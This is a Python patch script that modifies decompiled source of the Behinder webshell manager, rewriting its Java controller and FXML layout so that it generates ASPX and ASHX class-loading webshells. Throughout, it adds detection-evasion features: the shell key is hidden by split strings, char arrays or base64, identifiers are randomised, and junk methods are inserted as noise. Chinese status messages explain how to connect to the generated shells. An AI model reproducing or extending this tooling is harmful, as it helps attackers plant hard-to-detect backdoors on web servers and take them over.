# -*- coding: utf-8 -*-
"""Patch FreeShellPaneController + FXML: ASPX/CSharp tabs -> c6e class-loading shells.

Markers used inside generated Java snippets:
  @Q@  -> a plain double quote (Java string delimiter)
  @EQ@ -> an escaped double quote inside a Java string (backslash + quote)
  @NL@ -> an escaped newline inside a Java string (backslash + n)
"""
import io

BASE = "D:/" + chr(20912) + chr(34638) + chr(20108) + chr(24320) + "/work/decompiled-src/net/rebeyond/behinder/ui/"
CTRL = BASE + "controller/FreeShellPaneController.java"
FXML = BASE + "FreeShellPane.fxml"

Q = chr(34)
BS = chr(92)


def java(src):
    """Expand markers into real Java source characters."""
    return src.replace("@EQ@", BS + Q).replace("@Q@", Q).replace("@NL@", BS + "n")


# ---------------------------------------------------------------- controller
c = io.open(CTRL, encoding="utf-8").read()

# 1) drop invoker fields
c = c.replace(
    "    @FXML\n    private ComboBox<String> aspxInvokerCmb;\n",
    "")
c = c.replace(
    "    @FXML\n    private ComboBox<String> ashxInvokerCmb;\n",
    "")

# 2) combo init: remove invoker lists, retarget key hider lists
old_init = java("""        this.aspxInvokerCmb.setItems(FXCollections.observableArrayList(
                "链式直调（原版风格）",
                "语句拆分",
                "反射Assembly.Load"));
        this.aspxInvokerCmb.getSelectionModel().selectFirst();
        this.aspxKeyHiderCmb.setItems(FXCollections.observableArrayList(
                "随机拆分拼接",
                "char数组还原",
                "base64转换"));
        this.aspxKeyHiderCmb.getSelectionModel().selectFirst();
        this.ashxInvokerCmb.setItems(FXCollections.observableArrayList(
                "链式直调（原版风格）",
                "语句拆分",
                "反射Assembly.Load"));
        this.ashxInvokerCmb.getSelectionModel().selectFirst();
        this.ashxKeyHiderCmb.setItems(FXCollections.observableArrayList(
                "随机拆分拼接",
                "char数组还原",
                "base64转换"));
        this.ashxKeyHiderCmb.getSelectionModel().selectFirst();""")
new_init = java("""        this.aspxKeyHiderCmb.setItems(FXCollections.observableArrayList(
                "原文",
                "拆分拼接",
                "char数组还原",
                "base64转换"));
        this.aspxKeyHiderCmb.getSelectionModel().selectFirst();
        this.ashxKeyHiderCmb.setItems(FXCollections.observableArrayList(
                "原文",
                "拆分拼接",
                "char数组还原",
                "base64转换"));
        this.ashxKeyHiderCmb.getSelectionModel().selectFirst();""")
assert old_init in c, "combo init block not found"
c = c.replace(old_init, new_init)

# 3) new helpers, inserted before md5Hex
helpers = java("""    private String renderKey(int mode, String key) {
        if (mode == 1) {
            return @Q@static string k = @EQ@ + key.substring(0, 8) + @EQ@ + @EQ@ + key.substring(8) + @EQ@ + @Q@;@Q@;
        }
        if (mode == 2) {
            StringBuilder sb = new StringBuilder(@Q@static string k = new string(new char[]{@Q@);
            for (int i = 0; i < key.length(); i++) {
                if (i > 0) {
                    sb.append(',');
                }
                sb.append(@Q@(char)0x@Q@).append(Integer.toHexString(key.charAt(i)));
            }
            return sb.append(@Q@});@Q@).toString();
        }
        if (mode == 3) {
            String b64 = Base64.getEncoder().encodeToString(key.getBytes(java.nio.charset.StandardCharsets.UTF_8));
            return @Q@static string k = System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String(@EQ@ + b64 + @EQ@));@Q@;
        }
        return @Q@static string k = @EQ@ + key + @EQ@;@Q@;
    }

    private String randIdent(Random r, int len) {
        String al = @Q@abcdefghijklmnopqrstuvwxyz@Q@;
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < len; i++) {
            sb.append(al.charAt(r.nextInt(al.length())));
        }
        return sb.toString();
    }

    private String csharpFinish(String tpl, int keyMode, boolean rand, boolean junk, String key) {
        String old = @Q@static string k = @EQ@e45e329feb5d925b@EQ@;@Q@;
        tpl = tpl.replace(old, this.renderKey(keyMode, key));
        Random r = new Random();
        if (rand) {
            String m = this.randIdent(r, 3);
            tpl = tpl.replace(@Q@byte[] A(@Q@, @Q@byte[] @Q@ + m + @Q@(@Q@);
            tpl = tpl.replace(@Q@A(r, false)@Q@, m + @Q@(r, false)@Q@);
            tpl = tpl.replace(@Q@A(d, true)@Q@, m + @Q@(d, true)@Q@);
            if (tpl.contains(@Q@NodeHandler@Q@)) {
                String cls = @Q@H@Q@ + this.randIdent(r, 9);
                tpl = tpl.replace(@Q@NodeHandler@Q@, cls);
            }
        }
        if (junk) {
            StringBuilder j = new StringBuilder();
            for (int i = 0; i < 2; i++) {
                String fn = this.randIdent(r, 5);
                j.append(@Q@@NL@    static int @Q@).append(fn).append(@Q@(int x){return (x ^ @Q@).append(100 + r.nextInt(900)).append(@Q@) & 0xFFFF;}@Q@);
            }
            if (tpl.contains(@Q@public void ProcessRequest@Q@)) {
                tpl = tpl.replace(@Q@    public void ProcessRequest@Q@, j.toString() + @Q@@NL@    public void ProcessRequest@Q@);
            } else {
                tpl = tpl.replace(@Q@</script>@Q@, j.toString() + @Q@@NL@</script>@Q@);
            }
        }
        return tpl;
    }

    private String md5Hex(String s) throws Exception {""")
old_md5 = "    private String md5Hex(String s) throws Exception {"
assert old_md5 in c
c = c.replace(old_md5, helpers, 1)

# 4) rewrite genAspxShell body
old_aspx = java("""    @FXML
    public void genAspxShell() {
        try {
            String pass = this.readPass(this.aspxPassTxt);
            String key = this.md5Hex(pass).substring(0, 16);
            String tpl = this.readPreset("ashx_d3b_cmd.ashx", "ASPX", "ashx");
            tpl = tpl.replace("e45e329feb5d925b", key);
            if (this.aspxRandChk.isSelected()) {
                tpl = this.randomizeIds(tpl, new String[]{"Pd7r", "Bhx", "Gm", "Rl", "Ak", "Mc", "Sr", "Su"});
            }
            this.aspxResultTxt.setText(tpl);
            this.aspxStatusLabel.setText("ASPX 场景命令壳（d3b 形态，响应加密）生成完成，key 已按密码重写。IIS 承载（.ashx）；二开冰蝎加自定义头 X-Universal: ashx（响应为四步恢复格式，与翻译层兼容）。");
        } catch (Exception e) {
            this.aspxStatusLabel.setText("生成失败：" + e.getMessage());
        }
    }""")
new_aspx = java("""    @FXML
    public void genAspxShell() {
        try {
            String pass = this.readPass(this.aspxPassTxt);
            String key = this.md5Hex(pass).substring(0, 16);
            String tpl = this.readPreset("aspx_c6e_cls.aspx", "ASPX", "aspx");
            tpl = this.csharpFinish(tpl, this.aspxKeyHiderCmb.getSelectionModel().getSelectedIndex(),
                    this.aspxRandChk.isSelected(), this.aspxJunkChk.isSelected(), key);
            this.aspxResultTxt.setText(tpl);
            this.aspxStatusLabel.setText("ASPX 二开壳（官方类加载架构）生成完成：" + tpl.length()
                    + " 字节。连接：脚本类型 aspx + 加密类型 自定义 + 传输协议 c6e_ashx + 同一密码。");
        } catch (Exception e) {
            this.aspxStatusLabel.setText("生成失败：" + e.getMessage());
        }
    }""")
assert old_aspx in c, "genAspxShell not found"
c = c.replace(old_aspx, new_aspx)

# 5) rewrite genAshxShell body
old_ashx = java("""    @FXML
    public void genAshxShell() {
        try {
            String pass = this.readPass(this.ashxPassTxt);
            String key = this.md5Hex(pass).substring(0, 16);
            String tpl = this.readPreset("ashx_d3b_cmd.ashx", "ASHX", "ashx");
            tpl = tpl.replace("e45e329feb5d925b", key);
            if (this.ashxRandChk.isSelected()) {
                tpl = this.randomizeIds(tpl, new String[]{"Bhx", "Pd7r", "Gm", "Rl", "Ak", "Mc", "Sr", "Su"});
            }
            this.ashxResultTxt.setText(tpl);
            this.ashxStatusLabel.setText("ashx 通杀壳（d3b 命令壳，响应加密）生成完成，key 已按密码重写。IIS 承载；二开冰蝎加自定义头 X-Universal: ashx。");
        } catch (Exception e) {
            this.ashxStatusLabel.setText("生成失败：" + e.getMessage());
        }
    }""")
new_ashx = java("""    @FXML
    public void genAshxShell() {
        try {
            String pass = this.readPass(this.ashxPassTxt);
            String key = this.md5Hex(pass).substring(0, 16);
            String tpl = this.readPreset("ashx_c6e_cls.ashx", "ASHX", "ashx");
            tpl = this.csharpFinish(tpl, this.ashxKeyHiderCmb.getSelectionModel().getSelectedIndex(),
                    this.ashxRandChk.isSelected(), this.ashxJunkChk.isSelected(), key);
            this.ashxResultTxt.setText(tpl);
            this.ashxStatusLabel.setText("ASHX 二开壳（官方类加载架构）生成完成：" + tpl.length()
                    + " 字节。连接：脚本类型 aspx + 加密类型 自定义 + 传输协议 c6e_ashx + 同一密码。");
        } catch (Exception e) {
            this.ashxStatusLabel.setText("生成失败：" + e.getMessage());
        }
    }""")
assert old_ashx in c, "genAshxShell not found"
c = c.replace(old_ashx, new_ashx)

io.open(CTRL, "w", encoding="utf-8", newline="").write(c)
print("controller patched")

# -------------------------------------------------------------------- fxml
f = io.open(FXML, encoding="utf-8").read()

# ASPX tab: remove 执行方式 row, renumber rows
old_aspx_row = """                        <Label text="执行方式" GridPane.columnIndex="0" GridPane.rowIndex="1" />
                        <ComboBox fx:id="aspxInvokerCmb" prefWidth="320.0" GridPane.columnIndex="1" GridPane.rowIndex="1" />
                        <Label text="密钥隐藏" GridPane.columnIndex="0" GridPane.rowIndex="2" />
                        <ComboBox fx:id="aspxKeyHiderCmb" prefWidth="320.0" GridPane.columnIndex="1" GridPane.rowIndex="2" />
                        <CheckBox fx:id="aspxRandChk" selected="true" text="变量名随机化" GridPane.columnIndex="1" GridPane.rowIndex="3" />
                        <CheckBox fx:id="aspxJunkChk" selected="true" text="插入垃圾方法（script块噪声）" GridPane.columnIndex="1" GridPane.rowIndex="4" />
                        <HBox spacing="10.0" GridPane.columnIndex="1" GridPane.rowIndex="5">"""
new_aspx_row = """                        <Label text="密钥隐藏" GridPane.columnIndex="0" GridPane.rowIndex="1" />
                        <ComboBox fx:id="aspxKeyHiderCmb" prefWidth="320.0" GridPane.columnIndex="1" GridPane.rowIndex="1" />
                        <CheckBox fx:id="aspxRandChk" selected="true" text="变量名随机化" GridPane.columnIndex="1" GridPane.rowIndex="2" />
                        <CheckBox fx:id="aspxJunkChk" selected="true" text="插入垃圾方法（script块噪声）" GridPane.columnIndex="1" GridPane.rowIndex="3" />
                        <HBox spacing="10.0" GridPane.columnIndex="1" GridPane.rowIndex="4">"""
assert old_aspx_row in f, "aspx fxml row not found"
f = f.replace(old_aspx_row, new_aspx_row)

old_aspx_status = '<Label fx:id="aspxStatusLabel" text="ASPX：RijndaelManaged CBC（IV=密钥）+ 二进制 body，类名 U 已做字符还原。" wrapText="true" />'
new_aspx_status = '<Label fx:id="aspxStatusLabel" text="ASPX 二开壳：官方类加载架构（Assembly 反射 + AES/ECB），配原生协议 c6e_ashx。" wrapText="true" />'
assert old_aspx_status in f
f = f.replace(old_aspx_status, new_aspx_status)

# CSharp tab
old_ashx_row = """                        <Label text="执行方式" GridPane.columnIndex="0" GridPane.rowIndex="1" />
                        <ComboBox fx:id="ashxInvokerCmb" prefWidth="320.0" GridPane.columnIndex="1" GridPane.rowIndex="1" />
                        <Label text="密钥隐藏" GridPane.columnIndex="0" GridPane.rowIndex="2" />
                        <ComboBox fx:id="ashxKeyHiderCmb" prefWidth="320.0" GridPane.columnIndex="1" GridPane.rowIndex="2" />
                        <CheckBox fx:id="ashxRandChk" selected="true" text="变量名随机化" GridPane.columnIndex="1" GridPane.rowIndex="3" />
                        <CheckBox fx:id="ashxJunkChk" selected="true" text="插入垃圾方法（类内噪声）" GridPane.columnIndex="1" GridPane.rowIndex="4" />
                        <HBox spacing="10.0" GridPane.columnIndex="1" GridPane.rowIndex="5">"""
new_ashx_row = """                        <Label text="密钥隐藏" GridPane.columnIndex="0" GridPane.rowIndex="1" />
                        <ComboBox fx:id="ashxKeyHiderCmb" prefWidth="320.0" GridPane.columnIndex="1" GridPane.rowIndex="1" />
                        <CheckBox fx:id="ashxRandChk" selected="true" text="变量名随机化" GridPane.columnIndex="1" GridPane.rowIndex="2" />
                        <CheckBox fx:id="ashxJunkChk" selected="true" text="插入垃圾方法（类内噪声）" GridPane.columnIndex="1" GridPane.rowIndex="3" />
                        <HBox spacing="10.0" GridPane.columnIndex="1" GridPane.rowIndex="4">"""
assert old_ashx_row in f, "ashx fxml row not found"
f = f.replace(old_ashx_row, new_ashx_row)

old_ashx_status = '<Label fx:id="ashxStatusLabel" text="CSharp：生成 .ashx 通用处理程序（IHttpHandler），逻辑与 ASPX 同源，类名随机化。" wrapText="true" />'
new_ashx_status = '<Label fx:id="ashxStatusLabel" text="ASHX 二开壳：官方类加载架构（IHttpHandler + Assembly 反射 + AES/ECB），配原生协议 c6e_ashx。" wrapText="true" />'
assert old_ashx_status in f
f = f.replace(old_ashx_status, new_ashx_status)

io.open(FXML, "w", encoding="utf-8", newline="").write(f)
print("fxml patched")
